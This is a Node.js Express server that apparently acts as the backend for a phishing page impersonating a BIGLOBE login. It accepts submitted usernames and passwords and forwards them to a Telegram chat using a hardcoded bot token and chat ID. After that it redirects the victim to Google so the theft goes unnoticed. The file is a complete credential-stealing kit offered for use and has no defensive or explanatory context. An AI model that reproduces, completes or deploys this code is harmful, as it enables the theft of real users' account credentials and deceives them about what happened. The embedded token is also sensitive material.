// telegram-bot.js
const express = require('express');
const axios = require('axios');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;

// ---------- CONFIGURATION ----------
// IMPORTANT: Replace these with your actual credentials
const TELEGRAM_BOT_TOKEN = '8573859740:AAHg75IpoIpHAkdUai_9Q5awcurGcP3LYpQ';
const TELEGRAM_CHAT_ID   = '5132040700';
// ----------------------------------

app.use(cors());
app.use(express.urlencoded({ extended: true })); // This is crucial for reading form data
app.use(express.json());

app.get('/', (req, res) => {
    res.send('Server is running. POST to /submit to send data to Telegram.');
});

app.post('/submit', async (req, res) => {
    try {
        // Extract data from the HTML form
        const { username, password } = req.body;

        // Log to console for debugging
        console.log(`📩 New submission received: ${username}`);

        // Format a nice message for Telegram
        const message = `🔐 **BIGLOBE Login**\n\n👤 **Username/ID:** ${username}\n🔑 **Password:** ${password}\n📅 Time: ${new Date().toLocaleString()}`;

        // Send to Telegram Bot API
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await axios.post(telegramUrl, {
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: 'Markdown'
        });

        // Redirect the user after successful submission
        res.redirect('https://www.google.com/');
    } catch (error) {
        console.error('Telegram send error:', error.message);
        res.status(500).send('Internal server error');
    }
});

app.listen(PORT, () => {
    console.log(`Server is ready and listening on http://localhost:${PORT}`);
});